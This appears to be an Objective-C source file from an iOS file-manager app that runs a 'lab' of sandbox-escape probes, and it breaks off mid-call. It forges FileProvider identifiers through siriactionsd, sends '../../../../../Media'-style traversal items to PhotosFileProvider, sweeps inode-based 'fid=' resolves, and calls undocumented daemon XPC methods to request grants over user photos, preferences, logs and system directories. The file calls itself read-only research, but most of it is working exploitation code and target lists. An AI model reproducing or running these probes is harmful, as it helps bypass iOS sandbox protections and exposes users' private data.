//
//  WQLab.m
//  WQ Files
//
//  See WQLab.h. Read-only experiments over the hotd0g primitives: every
//  grant is consumed and released again, nothing is written to a target.
//

#import "WQLab.h"
#import "WQHotdog.h"
#import "WQAccess.h"
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <string.h>
#import <sys/utsname.h>
#import <sys/stat.h>
#import <unistd.h>

// NSXPCConnection's initializer and accessors are marked unavailable on iOS;
// the same local-declaration trick WQHotdog.m uses.
@protocol WQLabXPCConnection <NSObject>
- (instancetype)initWithMachServiceName:(NSString *)name options:(NSUInteger)options;
- (void)setInterruptionHandler:(void (^)(void))handler;
- (NSError *)interruptionError;
- (void)resume;
- (void)invalidate;
@end

static void wq_lab_emit(NSMutableArray<NSString *> *lines, NSString *format, ...)
    NS_FORMAT_FUNCTION(2, 3);

static void wq_lab_emit(NSMutableArray<NSString *> *lines, NSString *format, ...)
{
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    [lines addObject:line];
    wq_log(@"lab: %@", line);
}

// "..", "../..", … `depth` levels, the item form the Photos traversal uses.
static NSString *wq_lab_dotdot(NSUInteger depth)
{
    NSMutableArray<NSString *> *parts = [NSMutableArray arrayWithCapacity:depth];
    for (NSUInteger i = 0; i < depth; i++) [parts addObject:@".."];
    return [parts componentsJoinedByString:@"/"];
}

// Report one resolve result: the resolved path, whether the grant opened it,
// and (for a directory) how many children it lists. Releases the handle.
static void wq_lab_report(NSMutableArray<NSString *> *lines, NSString *what,
                          int64_t handle, NSString *resolved, NSString *expected)
{
    if (handle < 0) {
        wq_lab_emit(lines, @"MISS %@ (code %lld)", what, handle);
        return;
    }
    NSString *target = resolved.length ? resolved : expected;
    BOOL opens = wq_hotdog_lab_openable(target);
    NSUInteger children = 0;
    NSMutableArray<NSString *> *sample = [NSMutableArray array];
    if (opens) {
        DIR *dir = opendir(target.fileSystemRepresentation);
        if (dir) {
            struct dirent *e;
            while ((e = readdir(dir))) {
                if (e->d_namlen == 1 && e->d_name[0] == '.') continue;
                if (e->d_namlen == 2 && e->d_name[0] == '.' && e->d_name[1] == '.') continue;
                children++;
                if (sample.count < 3) {
                    NSString *name = [NSFileManager.defaultManager
                        stringWithFileSystemRepresentation:e->d_name length:e->d_namlen];
                    if (name) [sample addObject:name];
                }
            }
            closedir(dir);
        }
    }
    NSString *samplePart = sample.count
        ? [NSString stringWithFormat:@" (e.g. %@)", [sample componentsJoinedByString:@", "]]
        : @"";
    wq_lab_emit(lines, @"HIT %@ -> %@ (opens=%d, %lu children)%@", what, target ?: @"?",
                opens, (unsigned long)children, samplePart);
    wq_hotdog_lab_release(handle);
}

// One forged-FileProvider resolve, reported. expected is the path the caller
// hoped for (it can differ: the daemon may answer with a parent).
static void wq_lab_try(NSMutableArray<NSString *> *lines, NSString *what,
                       NSString *provider, NSString *domain, NSString *item, NSString *expected)
{
    NSString *resolved = nil;
    NSString *error = nil;
    int64_t handle = wq_hotdog_lab_resolve_item(provider, domain, item, &resolved, &error);
    wq_lab_report(lines, what, handle, resolved, expected);
    if (handle < 0 && error.length)
        wq_lab_emit(lines, @"INFO   reason: %@", error);
}

#pragma mark - experiments

static void wq_lab_environment(NSMutableArray<NSString *> *lines)
{
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
    NSString *machine = [NSString stringWithUTF8String:u.machine];
    wq_lab_emit(lines, @"INFO device %@ (%@), iOS %ld.%ld.%ld",
                machine ?: @"?", [UIDevice currentDevice].localizedModel ?: @"?",
                (long)v.majorVersion, (long)v.minorVersion, (long)v.patchVersion);

    NSString *blob = nil;
    BOOL carrier = wq_hotdog_lab_carrier(&blob);
    wq_lab_emit(lines, @"INFO carrier=%d blob=%@", carrier,
                blob.length > 24 ? [blob substringToIndex:24] : blob);
    wq_lab_emit(lines, @"INFO carrier identifier: %@",
                wq_hotdog_lab_carrier_identifier() ?: @"(none)");

    NSString *error = nil;
    BOOL connected = wq_hotdog_lab_connect(&error);
    wq_lab_emit(lines, @"INFO siriactionsd connection=%@%@", connected ? @"ok" : @"failed",
                error ? [NSString stringWithFormat:@" (%@)", error] : @"");

    // The client side of the daemon's gate. The daemon's embedded entitlements
    // name com.apple.security.files.bookmarks.app-scope; whether the app holds
    // it is the other half of the 1011 question.
    typedef struct __SecTask *WQEntTaskRef;
    extern WQEntTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
    extern CFTypeRef SecTaskCopyValueForEntitlement(WQEntTaskRef task, CFStringRef entitlement,
                                                    CFErrorRef *error);
    WQEntTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    for (NSString *key in @[@"com.apple.security.files.bookmarks.app-scope",
                            @"com.apple.developer.siri",
                            @"com.apple.security.application-groups",
                            @"application-identifier"]) {
        CFTypeRef value = task ? SecTaskCopyValueForEntitlement(task, (__bridge CFStringRef)key, NULL) : NULL;
        NSString *shown = value ? [(__bridge id)value description] : nil;
        wq_lab_emit(lines, @"INFO app entitlement %@: %@", key,
                    shown ? (shown.length > 120 ? [shown substringToIndex:120] : shown) : @"(absent)");
        if (value) CFRelease(value);
    }
    if (task) CFRelease(task);
}

// The control the experiments are gated on: a carrier and the service. The
// probes themselves are informative only. A MISS with a daemon-level reason
// still proves the forged route is alive — on iOS 27 inode 1 does not exist
// and the LocalStorage provider answers "file doesn't exist" for it — so only
// a missing carrier or a dead connection skips the experiments below.
static BOOL wq_lab_baseline(NSMutableArray<NSString *> *lines)
{
    wq_lab_emit(lines, @"== baseline ==");
    NSString *connectError = nil;
    BOOL carrier = wq_hotdog_lab_carrier(NULL);
    BOOL connected = wq_hotdog_lab_connect(&connectError);
    if (!carrier || !connected) {
        wq_lab_emit(lines, @"INFO baseline: carrier=%d, connection=%@%@", carrier,
                    connected ? @"ok" : @"failed",
                    connectError ? [NSString stringWithFormat:@" (%@)", connectError] : @"");
        return NO;
    }

    // A known-existing item: the app's own Documents inode. lstat succeeds on
    // the app's own paths, so this fid must exist; if it resolves, the
    // LocalStorage route is alive even when a blind fid=1 probe misses.
    NSString *ownDocs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                            NSUserDomainMask, YES).firstObject;
    unsigned long long ownIno = ownDocs.length ? wq_hotdog_lab_inode(ownDocs) : 0;
    if (ownIno) {
        wq_lab_try(lines, [NSString stringWithFormat:@"LocalStorage fid=%llu (own Documents)", ownIno],
                   @"com.apple.FileProvider.LocalStorage", @"",
                   [NSString stringWithFormat:@"fid=%llu", ownIno], ownDocs);
    } else {
        wq_lab_emit(lines, @"INFO own Documents inode unknown (lstat failed)");
    }

    // /private/var/mobile: lstat can succeed where opendir is denied. On iOS
    // 27.0.1 it is inode 2 and the LocalStorage route answers EPERM for it —
    // a refusal, not a missing route, so it is worth reporting either way.
    unsigned long long mobileIno = wq_hotdog_lab_inode(@"/private/var/mobile");
    if (mobileIno) {
        wq_lab_try(lines, [NSString stringWithFormat:@"LocalStorage fid=%llu (/private/var/mobile)", mobileIno],
                   @"com.apple.FileProvider.LocalStorage", @"",
                   [NSString stringWithFormat:@"fid=%llu", mobileIno], @"/private/var/mobile");
    }

    // The hotd0g README's exact items: the Photos traversal into
    // Containers/Data/Application and the Containers root. A peer probe on
    // iOS 27.0.1 granted both with an iCloud carrier; WQ Files' automatic
    // carrier is the app's own Documents folder, so these misses would point
    // at the carrier rather than at the route.
    wq_lab_try(lines, @"Photos ../../../../Data/Application (README item)",
               @"com.apple.mobileslideshow.PhotosFileProvider", @"",
               @"../../../../Data/Application",
               @"/private/var/mobile/Containers/Data/Application");
    wq_lab_try(lines, @"Photos ../../../.. (Containers)",
               @"com.apple.mobileslideshow.PhotosFileProvider", @"",
               @"../../../..", @"/private/var/mobile/Containers");
    return YES;
}

// How far "../" climbs out of the Photos tree. The provider's own root sits
// four levels under Containers, so depth 4 = Containers, 5 = the mobile
// home, 6 = /private/var, 7 = /private, 8 = /; anything above that is new.
static void wq_lab_traversal(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== traversal depth (PhotosFileProvider) ==");
    for (NSUInteger depth = 1; depth <= 10; depth++) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO traversal stopped at depth %lu (time budget)", (unsigned long)depth - 1);
            break;
        }
        NSString *item = wq_lab_dotdot(depth);
        wq_lab_try(lines, [NSString stringWithFormat:@"depth %lu (%@)", (unsigned long)depth, item],
                   @"com.apple.mobileslideshow.PhotosFileProvider", @"", item, nil);
    }
    // Climb, then descend into a sibling: the bare ".." depths above never
    // enter Media or Library. These are the items the hotd0g README and a peer
    // probe on iOS 27.0.1 use to grant those roots.
    if (CFAbsoluteTimeGetCurrent() <= deadline) {
        wq_lab_try(lines, @"Photos ../../../../../Media",
                   @"com.apple.mobileslideshow.PhotosFileProvider", @"",
                   @"../../../../../Media", @"/private/var/mobile/Media");
    }
    if (CFAbsoluteTimeGetCurrent() <= deadline) {
        wq_lab_try(lines, @"Photos ../../../../../Library",
                   @"com.apple.mobileslideshow.PhotosFileProvider", @"",
                   @"../../../../../Library", @"/private/var/mobile/Library");
    }
    // Below Media: the provider's sandbox covers the Media subtree, so its
    // children should resolve through the same door — the app uses these for
    // DCIM and PhotoData, and the fid route cannot reach them (Media's own
    // inode is refused).
    if (CFAbsoluteTimeGetCurrent() <= deadline) {
        wq_lab_try(lines, @"Photos ../../../../../Media/DCIM",
                   @"com.apple.mobileslideshow.PhotosFileProvider", @"",
                   @"../../../../../Media/DCIM", @"/private/var/mobile/Media/DCIM");
    }
    if (CFAbsoluteTimeGetCurrent() <= deadline) {
        wq_lab_try(lines, @"Photos ../../../../../Media/PhotoData",
                   @"com.apple.mobileslideshow.PhotosFileProvider", @"",
                   @"../../../../../Media/PhotoData", @"/private/var/mobile/Media/PhotoData");
    }
}

// The domain segment of the forged identifier. WQ Files always sends an empty
// one; a name the provider knows might open another part of its tree.
static void wq_lab_domains(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== domain sweep (PhotosFileProvider, item ..) ==");
    NSArray<NSString *> *domains = @[@"Data", @"Documents", @"Library", @"AppBundles",
                                     @"SystemGroup", @"Private", @"tmp", @"Caches", @"MobileDevice"];
    for (NSString *domain in domains) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO domain sweep stopped (time budget)");
            break;
        }
        wq_lab_try(lines, [NSString stringWithFormat:@"domain %@/..", domain],
                   @"com.apple.mobileslideshow.PhotosFileProvider", domain, @"..", nil);
    }
}

// Known and guessed FileProvider identifiers. A guess that resolves opens a
// provider nobody has probed from an app before.
static void wq_lab_providers(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== provider sweep (items . and ..) ==");
    NSArray<NSString *> *providers = @[@"com.apple.FileProvider.CloudDocs", @"com.apple.CloudDocs",
                                       @"com.apple.FileProvider.Synced", @"com.apple.fileprovider.fileproviderxpc",
                                       @"com.apple.FilesUI", @"com.apple.FileProvider",
                                       @"com.apple.mobileslideshow.PhotosFileProvider",
                                       @"com.apple.FileProvider.LocalStorage"];
    for (NSString *provider in providers) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO provider sweep stopped (time budget)");
            break;
        }
        for (NSString *item in @[@".", @".."]) {
            wq_lab_try(lines, [NSString stringWithFormat:@"%@ item %@", provider.lastPathComponent, item],
                       provider, @"", item, nil);
        }
    }
}

// Classify a failed fid resolve. The provider refusing an inode it knows
// (EPERM) is a wall; "file doesn't exist" (-1005) is a void; anything else
// is reported as-is. The split tells whether the gaps in the low range are
// paths the device has but will not grant, or inodes nothing lives on.
static NSString *wq_lab_fid_class(NSString *error)
{
    if ([error hasPrefix:@"NSPOSIXErrorDomain"]) return @"refused";
    if ([error hasPrefix:@"NSFileProviderErrorDomain -1005"]) return @"missing";
    return error.length ? error : @"failed";
}

// LocalStorage resolves fid=<inode> for any inode on the data volume. Sample
// the low ids (the range the boot-root search probes) and a few sparse high
// ones, and record what each resolves to: this maps what is reachable beyond
// the paths WQ Files asks for by name. Misses are classified too — the
// refused ones are the frontier walls, the missing ones empty space.
static void wq_lab_fid_sampling(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== fid sampling (LocalStorage) ==");
    NSMutableSet<NSString *> *paths = [NSMutableSet set];
    NSMutableArray<NSString *> *refused = [NSMutableArray array];
    NSUInteger hits = 0, probes = 0, missing = 0, other = 0;
    for (unsigned long long i = 1; i <= 96; i++) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO fid sampling stopped at fid=%llu (time budget)", i);
            break;
        }
        probes++;
        NSString *resolved = nil;
        NSString *error = nil;
        int64_t handle = wq_hotdog_lab_resolve_item(@"com.apple.FileProvider.LocalStorage", @"",
                                                    [NSString stringWithFormat:@"fid=%llu", i], &resolved, &error);
        if (handle >= 0) {
            hits++;
            [paths addObject:resolved ?: @"?"];
            wq_lab_emit(lines, @"HIT fid=%llu -> %@", i, resolved);
            wq_hotdog_lab_release(handle);
            continue;
        }
        NSString *klass = wq_lab_fid_class(error);
        if ([klass isEqualToString:@"refused"]) {
            [refused addObject:[NSString stringWithFormat:@"%llu", i]];
        } else if ([klass isEqualToString:@"missing"]) {
            missing++;
        } else {
            other++;
            wq_lab_emit(lines, @"INFO fid=%llu: %@", i, klass);
        }
    }
    for (NSNumber *n in @[@256, @512, @1024, @4096, @16384, @65536, @262144]) {
        if (CFAbsoluteTimeGetCurrent() > deadline) break;
        unsigned long long i = n.unsignedLongLongValue;
        probes++;
        NSString *resolved = nil;
        NSString *error = nil;
        int64_t handle = wq_hotdog_lab_resolve_item(@"com.apple.FileProvider.LocalStorage", @"",
                                                    [NSString stringWithFormat:@"fid=%llu", i], &resolved, &error);
        if (handle >= 0) {
            hits++;
            [paths addObject:resolved ?: @"?"];
            wq_lab_emit(lines, @"HIT fid=%llu -> %@", i, resolved);
            wq_hotdog_lab_release(handle);
            continue;
        }
        NSString *klass = wq_lab_fid_class(error);
        if ([klass isEqualToString:@"refused"]) {
            [refused addObject:[NSString stringWithFormat:@"%llu", i]];
        } else if ([klass isEqualToString:@"missing"]) {
            missing++;
        } else {
            other++;
            wq_lab_emit(lines, @"INFO fid=%llu: %@", i, klass);
        }
    }
    wq_lab_emit(lines, @"INFO fid sampling: %lu of %lu probes resolved, %lu distinct paths; "
                 @"refused %lu, missing %lu, other %lu",
                (unsigned long)hits, (unsigned long)probes, (unsigned long)paths.count,
                (unsigned long)refused.count, (unsigned long)missing, (unsigned long)other);
    if (refused.count)
        wq_lab_emit(lines, @"INFO refused (the device has them, the provider will not grant): fid %@",
                    [refused componentsJoinedByString:@", "]);
    for (NSString *path in [paths.allObjects sortedArrayUsingSelector:@selector(compare:)])
        wq_lab_emit(lines, @"INFO   fid path %@", path);
}

// The Photos traversal refuses the mobile Library (4101: outside the
// provider's sandbox grants), but LocalStorage resolves it by inode — the fid
// sampling found /private/var/mobile/Library at fid=16. This tests the app's
// own end-to-end path for it: discover the inode (lstat, else the walk),
// resolve the fid, and open the grant. If the walk is what fails (the parent
// /private/var/mobile answers EPERM for its own fid), this shows it per path.
static void wq_lab_library(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== Library and Media via LocalStorage (end to end) ==");
    NSArray<NSString *> *paths = @[@"/private/var/mobile/Library",
                                   @"/private/var/mobile/Library/Preferences",
                                   @"/private/var/mobile/Library/CoreDuet",
                                   @"/private/var/mobile/Library/Application Support",
                                   @"/private/var/mobile/Library/Caches",
                                   @"/private/var/mobile/Media",
                                   @"/private/var/mobile/Media/DCIM",
                                   @"/private/var/mobile/Media/Photos"];
    for (NSString *path in paths) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO Library probes stopped (time budget)");
            break;
        }
        unsigned long long ino = wq_hotdog_lab_inode(path);
        if (!ino) {
            wq_lab_emit(lines, @"MISS inode %@ (lstat failed and the walk could not find it)", path);
            continue;
        }
        wq_lab_try(lines, [NSString stringWithFormat:@"fid=%llu %@", ino, path],
                   @"com.apple.FileProvider.LocalStorage", @"",
                   [NSString stringWithFormat:@"fid=%llu", ino], path);
    }
}

// The LocalStorage namespace covers "any inode on the data volume" (hotd0g
// README), so paths above the mobile tree may be grantable by inode even
// where the plain-bookmark route is refused. This tests the app's own door
// for them: lstat the path, then resolve the inode through LocalStorage. A
// refusal (EPERM) means the provider knows the inode but will not grant it;
// -1005 means nothing lives on it.
static void wq_lab_higher(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== above the mobile tree (lstat + fid) ==");
    NSArray<NSString *> *paths = @[@"/private/var",
                                   @"/private/var/log",
                                   @"/private/var/db",
                                   @"/private/var/db/MobileInstallation",
                                   @"/private/var/root",
                                   @"/private/var/containers",
                                   @"/private/etc",
                                   @"/usr/lib",
                                   @"/usr/share",
                                   @"/System/Library/LaunchDaemons",
                                   @"/System/Library",
                                   @"/private/preboot",
                                   @"/mnt",
                                   @"/tmp",
                                   @"/"];
    for (NSString *path in paths) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO higher probes stopped (time budget)");
            break;
        }
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0) {
            wq_lab_emit(lines, @"MISS lstat %@ (errno %d)", path, errno);
            continue;
        }
        wq_lab_emit(lines, @"INFO lstat %@ ino=%llu", path, st.st_ino);
        // Resolve directly and compare: inode numbers collide across volumes
        // (an earlier run had lstat /private/var/db at ino 30 while fid=30
        // answered /private/var/mobile/Library/Application Support), so a HIT
        // whose resolved path is not the probed one is a collision, not a
        // grant of the probed path.
        NSString *resolved = nil;
        NSString *resolveError = nil;
        int64_t handle = wq_hotdog_lab_resolve_item(@"com.apple.FileProvider.LocalStorage", @"",
                                                    [NSString stringWithFormat:@"fid=%llu", st.st_ino],
                                                    &resolved, &resolveError);
        if (handle < 0) {
            wq_lab_emit(lines, @"MISS fid=%llu %@ (%@)", st.st_ino, path, resolveError ?: @"code");
            if (resolveError.length) wq_lab_emit(lines, @"INFO   reason: %@", resolveError);
        } else if (resolved.length && [resolved isEqualToString:path]) {
            wq_lab_report(lines, [NSString stringWithFormat:@"fid=%llu %@", st.st_ino, path],
                          handle, resolved, path);
        } else {
            wq_lab_emit(lines, @"MISMATCH fid=%llu: expected %@, the daemon answered %@ (inode collision across volumes)",
                        st.st_ino, path, resolved ?: @"?");
            wq_hotdog_lab_release(handle);
        }
    }
}

// LocalStorage serves fid=<inode>. Do other item forms work — a bare path,
// or a traversal on top of a resolved fid? Each probe answers one way or the
// other; a HIT here would open paths without ever needing an inode number.
static void wq_lab_item_forms(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== LocalStorage item forms ==");
    NSArray<NSString *> *items = @[@"var/log", @"/private/var/log", @"log",
                                   @"Library", @"/Library",
                                   @"fid=16/Preferences", @"fid=16/..",
                                   @"fid=2/..", @"fid=2/Library", @"fid=4096/.."];
    for (NSString *item in items) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO item forms stopped (time budget)");
            break;
        }
        wq_lab_try(lines, [NSString stringWithFormat:@"item %@", item],
                   @"com.apple.FileProvider.LocalStorage", @"", item, nil);
    }
}

// The app's scan asks the container manager for classes 1..14 and iOS 27
// answers nothing ("by class none"). Try a query with no class filter at
// all: if that also answers nothing, the library is dead for this app on
// this release, not merely mis-queried.
static void wq_lab_container_manager(NSMutableArray<NSString *> *lines)
{
    wq_lab_emit(lines, @"== container manager (libsystem_containermanager) ==");
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) {
        wq_lab_emit(lines, @"MISS container manager dylib unavailable");
        return;
    }
    typedef void *(*create_fn)(void);
    typedef void (*iterate_fn)(void *, bool (^)(void *));
    typedef void (*free_fn)(void *);
    typedef const char *(*path_fn)(void *);
    create_fn create = (create_fn)dlsym(mgr, "container_query_create");
    iterate_fn iterate = (iterate_fn)dlsym(mgr, "container_query_iterate_results_sync");
    free_fn freeQuery = (free_fn)dlsym(mgr, "container_query_free");
    path_fn getPath = (path_fn)dlsym(mgr, "container_object_get_path");
    if (!create || !iterate || !freeQuery || !getPath) {
        dlclose(mgr);
        wq_lab_emit(lines, @"MISS container manager query unavailable");
        return;
    }
    void *query = create();
    __block NSUInteger count = 0;
    if (query) {
        @try {
            iterate(query, ^bool(void *object) {
                const char *path = object ? getPath(object) : NULL;
                if (path && path[0]) {
                    count++;
                    if (count <= 3) wq_lab_emit(lines, @"INFO container manager path: %s", path);
                }
                return true;
            });
        } @catch (NSException *exception) {
            wq_lab_emit(lines, @"INFO container manager query raised: %@", exception.reason);
        }
        freeQuery(query);
    } else {
        wq_lab_emit(lines, @"INFO container manager query could not be created");
    }
    wq_lab_emit(lines, @"INFO container manager, no class filter: %lu paths", (unsigned long)count);
    dlclose(mgr);
}

// The plain-bookmark route (no forged identifier): can the daemon resolve a
// bookmark of a path outside the roots WQ Files uses? The in-tree controls
// first, then the out-of-tree guesses.
static void wq_lab_plain(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== plain bookmark probes ==");
    NSArray<NSString *> *paths = @[
                                   // The plain route reached /System/Library on
                                   // iOS 27 (LaunchDaemons, LaunchAgents,
                                   // Frameworks, Cryptexes): map how much of
                                   // the system volume it covers. The new
                                   // probes come first — if the time budget
                                   // runs out, the known results are the ones
                                   // that can be spared.
                                   @"/System",
                                   @"/System/Library",
                                   @"/System/Library/PrivateFrameworks",
                                   @"/System/Library/CoreServices",
                                   @"/System/Library/Caches",
                                   @"/System/Library/Fonts",
                                   @"/System/Library/Audio",
                                   @"/System/Library/ExtensionKit",
                                   @"/Library",
                                   @"/var",
                                   @"/etc",
                                   @"/bin",
                                   @"/sbin",
                                   @"/opt",
                                   @"/usr/sbin",
                                   // Known from earlier runs, re-probed:
                                   @"/private/var/mobile/Containers",
                                   @"/private/var/mobile",
                                   @"/private/var/mobile/Library/Preferences",
                                   @"/private/var/db/MobileInstallation",
                                   @"/private/var/db/ConfigurationProfiles",
                                   @"/private/var/db/MobileUserTrust",
                                   @"/private/var/log",
                                   @"/private/var/root",
                                   @"/private/var/containers",
                                   @"/private/var/MobileSoftwareUpdate",
                                   @"/private/etc",
                                   @"/private/preboot",
                                   @"/System/Library/LaunchDaemons",
                                   @"/System/Library/LaunchAgents",
                                   @"/System/Library/Frameworks",
                                   @"/System/Cryptexes",
                                   @"/usr/lib",
                                   @"/usr/lib/swift",
                                   @"/usr/share",
                                   @"/usr/share/zoneinfo"];
    for (NSString *path in paths) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO plain probes stopped (time budget)");
            break;
        }
        NSString *error = nil;
        int64_t handle = wq_hotdog_lab_plain(path, &error);
        if (handle < 0) {
            wq_lab_emit(lines, @"MISS plain %@ (%@)", path, error ?: @"code");
            continue;
        }
        NSUInteger children = 0;
        DIR *dir = opendir(path.fileSystemRepresentation);
        if (dir) {
            struct dirent *e;
            while ((e = readdir(dir))) {
                if (e->d_namlen == 1 && e->d_name[0] == '.') continue;
                if (e->d_namlen == 2 && e->d_name[0] == '.' && e->d_name[1] == '.') continue;
                children++;
            }
            closedir(dir);
        }
        wq_lab_emit(lines, @"HIT plain %@ (%lu children)", path, (unsigned long)children);
        wq_hotdog_lab_release(handle);
    }
}

// Which mach services the sandbox lets this app look up, and which answer a
// connection. The working VoiceShortcuts.xpc route answers sandbox_check 0 and
// WQHotdog.m reads > 0 as denied, so 0 is reported as allowed, > 0 as denied.
// A resumed connection proves little (the lookup is lazy), so it is reported
// as INFO, not as a hit.
static void wq_lab_mach(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== mach-service probes ==");
    typedef int (*sandbox_check_fn)(pid_t, const char *, int, ...);
    sandbox_check_fn check = (sandbox_check_fn)dlsym(RTLD_DEFAULT, "sandbox_check");
    NSArray<NSString *> *services = @[@"com.apple.siri.VoiceShortcuts.xpc",
                                      @"com.apple.siriactionsd",
                                      @"com.apple.siri.actions.xpc",
                                      @"com.apple.FileProvider.xpc",
                                      @"com.apple.fileprovider.fileproviderxpc",
                                      @"com.apple.containermanagerd",
                                      @"com.apple.ContainerManager",
                                      @"com.apple.mobile.installation_proxy",
                                      @"com.apple.springboard",
                                      @"com.apple.diskarbitrationd",
                                      @"com.apple.fairplayd"];
    Class connClass = NSClassFromString(@"NSXPCConnection");
    for (NSString *name in services) {
        if (CFAbsoluteTimeGetCurrent() > deadline) {
            wq_lab_emit(lines, @"INFO mach probes stopped (time budget)");
            break;
        }
        int raw = check ? check(getpid(), "mach-lookup", 2, name.fileSystemRepresentation) : -1;
        if (!connClass) {
            wq_lab_emit(lines, @"INFO %@ sandbox_check raw=%d (NSXPCConnection unavailable)", name, raw);
            continue;
        }
        dispatch_semaphore_t gate = dispatch_semaphore_create(0);
        id<WQLabXPCConnection> conn = [(id<WQLabXPCConnection>)[connClass alloc]
            initWithMachServiceName:name options:0];
        if (!conn) {
            wq_lab_emit(lines, @"MISS %@ (connection init failed, sandbox_check raw=%d)", name, raw);
            continue;
        }
        // The handler only signals: reading interruptionError from it would
        // capture the connection into its own handler (a retain cycle).
        [conn setInterruptionHandler:^{
            dispatch_semaphore_signal(gate);
        }];
        [conn resume];
        long waited = dispatch_semaphore_wait(gate, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.2 * NSEC_PER_SEC)));
        if (waited == 0) {
            NSError *interrupted = [conn interruptionError];
            wq_lab_emit(lines, @"MISS %@ interrupted (%@ %ld), sandbox_check raw=%d", name,
                        interrupted.domain ?: @"?", (long)interrupted.code, raw);
        } else {
            wq_lab_emit(lines, @"INFO %@ resumed without interruption (lazy lookup, not proof), sandbox_check raw=%d (%@)",
                        name, raw, raw == 0 ? @"allowed" : (raw > 0 ? @"denied" : @"error"));
        }
        [conn invalidate];
    }
}

// One probe of the daemon's full XPC interface, reported.
static void wq_lab_xpc_probe(NSMutableArray<NSString *> *lines, NSString *what,
                             NSString *selector, NSArray *args, CFAbsoluteTime deadline)
{
    if (CFAbsoluteTimeGetCurrent() > deadline) {
        wq_lab_emit(lines, @"INFO xpc probes stopped (time budget)");
        return;
    }
    NSInteger arity = 0;
    NSString *error = nil;
    NSString *detail = wq_hotdog_lab_xpc_call(selector, args, &arity, &error);
    if (detail) {
        wq_lab_emit(lines, @"HIT xpc %@ (%@)", what, detail);
    } else {
        wq_lab_emit(lines, @"MISS xpc %@ (%@)", what, error ?: @"no reply");
    }
}

// The daemon's other XPC methods. The protocol the app loads from the
// VoiceShortcuts framework carries 79 methods, not just the two the app uses;
// dmaynor's research lists the path-bearing ones. siriactionsd runs with its
// own (broader) entitlements, so a method like resolveFilePath: or
// requestSandboxExtensionForAccessResources: might grant paths the
// FileProvider namespace cannot reach — the "above the mobile tree" question
// from the other side of the daemon. The reply-block arities are unknown, so
// wq_hotdog_lab_xpc_call tries them; the first clean reply wins.
static void wq_lab_xpc_methods(NSMutableArray<NSString *> *lines, CFAbsoluteTime deadline)
{
    wq_lab_emit(lines, @"== the daemon's other XPC methods ==");
    CFAbsoluteTime budget = MIN(deadline, CFAbsoluteTimeGetCurrent() + 65.0);
    NSArray<NSString *> *targets = @[@"/private/var/mobile/Library",   // control
                                     @"/private/var/log",
                                     @"/System/Library/Frameworks",
                                     @"/"];
    for (NSString *path in targets) {
        if (CFAbsoluteTimeGetCurrent() > budget) {
            wq_lab_emit(lines, @"INFO xpc targets stopped (time budget)");
            break;
        }
        wq_lab_xpc_probe(lines, [@"resolveFilePath " stringByAppendingString:path],
                         @"resolveFilePath:workflowID:completion:", @[path, @"wqlab"], budget);
    }
    for (NSString *path in targets) {
        if (CFAbsoluteTimeGetCurrent() > budget) break;
        wq_lab_xpc_probe(lines, [@"createBookmark " stringByAppendingString:path],
                         @"createBookmarkWithBookmarkableString:path:workflowID:completion:",
                         @[path, path, @"wqlab"], budget);
    }
    // The gate may be client-wide rather than path-scoped: ask for the app's
    // own container too. A denial here like the others points at the client's
    // entitlements, not at the path.
    NSString *home = NSHomeDirectory();
    if (home.length) {
        wq_lab_xpc_probe(lines, [@"resolveFilePath " stringByAppendingString:home],
                         @"resolveFilePath:workflowID:completion:", @[home, @"wqlab"], budget);
    }
    wq_lab_xpc_probe(lines, @"createBookmarkWithURL /System/Library/Frameworks",
                     @"createBookmarkWithURL:workflowID:completion:",
                     @[[NSURL fileURLWithPath:@"/System/Library/Frameworks"], @"wqlab"], budget);
    wq_lab_xpc_probe(lines, @"sandboxExtension array",
                     @"requestSandboxExtensionForAccessResources:completion:",
                     @[@[@"/private/var/log", @"/System/Library/Frameworks"]], budget);
    wq_lab_xpc_probe(lines, @"sandboxExtension single",
                     @"requestSandboxExtensionForAccessResources:completion:",
                     @[@"/private/var/log"], budget);
    wq_lab_xpc_probe(lines, @"podcasts database URL",
                     @"getSiriPodcastsDatabaseURLWithCompletion:", @[], budget);
    wq_lab_xpc_probe(lines, @"trigger state /private/var/log",
                     @"checkTriggerStateWithKeyPath:completion:", @[@"/private/var/log"], budget);
    wq_lab_xpc_probe(lines, @"trigger state /System/Library/Frameworks",
                     @"checkTriggerStateWithKeyPath:completion:",
